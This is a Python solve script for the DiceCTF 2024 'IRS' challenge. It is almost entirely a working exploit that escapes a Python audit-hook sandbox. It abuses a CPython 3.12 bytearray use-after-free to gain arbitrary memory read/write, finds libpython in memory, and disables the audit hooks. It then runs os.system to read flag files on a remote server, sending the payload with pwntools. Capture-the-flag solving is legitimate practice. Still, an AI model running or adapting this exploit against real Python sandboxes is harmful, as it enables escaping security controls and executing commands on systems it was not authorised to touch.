#!/usr/bin/env python3
# DiceCTF Quals 2024 "IRS" — Python audit-hook sandbox escape (kmh)
#
# Technique (adapted from the public writeup "Finally, harmony", 2 solves):
#   1. Leak dict.__getitem__ via `"{__getitem__.xx}".format_map(vars(dict))`
#      (AttributeError.obj quirk) -> arbitrary attribute access without
#      `.attr`/`[..]` syntax.
#   2. Reach os.system via object.__subclasses__ -> os._wrap_close.__init__.__globals__.
#   3. Trigger CPython GH-91153 bytearray.__index__ UAF -> a bytearray `memory`
#      with ob_size=0x0100000000000000 and ob_bytes=NULL -> arbitrary read/write.
#   4. Find libpython3.12.so.1.0 base by scanning downward from a type pointer
#      for the ELF magic (\x7fELF, EI_CLASS==2).
#   5. NULL out C-level audit hook head `_PyRuntime.audit_hooks.head`
#      = base + 0x5accc0 + 0xbf8  (offsets for python:3.12.1-slim-bookworm,
#      the exact challenge image; verified via nm/objdump on that libpython).
#   6. os.system("cat /flag* ...") — no audit hook -> flag printed.
#
# The payload is sent line-by-line via the `input("> ")` loop; it MUST contain
# no blank lines (a blank line terminates input), then a blank line ends it.

import sys
from pwn import remote, context

context.log_level = "error"

PAYLOAD = r'''try:
    "{__getitem__.xx}".format_map(vars(dict))
except Exception as e:
    global g
    g = e.obj
gi = lambda o, k: g(dict(vars(o)), k)
baset = g(dict(vars(bytearray)), "__setitem__")
baget = g(dict(vars(bytearray)), "__getitem__")
ga = g(g(globals(), "__builtins__"), "getattr")
def rq(mem, addr):
    global baget
    b = []
    for i in range(8):
        b.append(baget(mem, addr + i))
    return int.from_bytes(bytes(b), "little")
def getptr(func):
    a, b = str(func).split("0x")
    a, b = b.split(">")
    return int(a, 16)
class B:
    def __index__(self):
        global memory, uaf
        del uaf[:]
        memory = bytearray()
        uaf.extend([0] * 56)
        return 1
uaf = bytearray(56)
baset(uaf, 23, B())
subcls = g(dict(vars(type)), "__subclasses__")(object)
wc, = [cls for cls in subcls if "wrap_close" in str(cls)]
glob = ga(gi(wc, "__init__"), "__globals__")
system = g(glob, "system")
mw = ga(system, "__init__")
mw_addr = getptr(mw)
sys_obj = rq(memory, mw_addr + 24)
tp = rq(memory, sys_obj + 8)
addr = tp & (~0xfff)
base = 0
for k in range(262144):
    v = rq(memory, addr)
    if (v & 0xffffffff) == 0x464c457f and ((v >> 32) & 0xff) == 2:
        base = addr
        break
    addr = addr - 0x1000
runtime = base + 0x5accc0
head = runtime + 0xbf8
for i in range(8):
    baset(memory, head + i, 0)
system("cat /flag* /srv/flag* 2>/dev/null")'''


def solve(host, port):
    r = remote(host, port)
    r.recvuntil(b"Enter your code:")
    # sendline adds the terminating blank line after the final payload line
    r.sendline(PAYLOAD.encode())
    out = r.recvall(timeout=8)
    r.close()
    return out


if __name__ == "__main__":
    host = sys.argv[1] if len(sys.argv) > 1 else "mc.ax"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 31337
    out = solve(host, port)
    print(out.decode(errors="replace"))
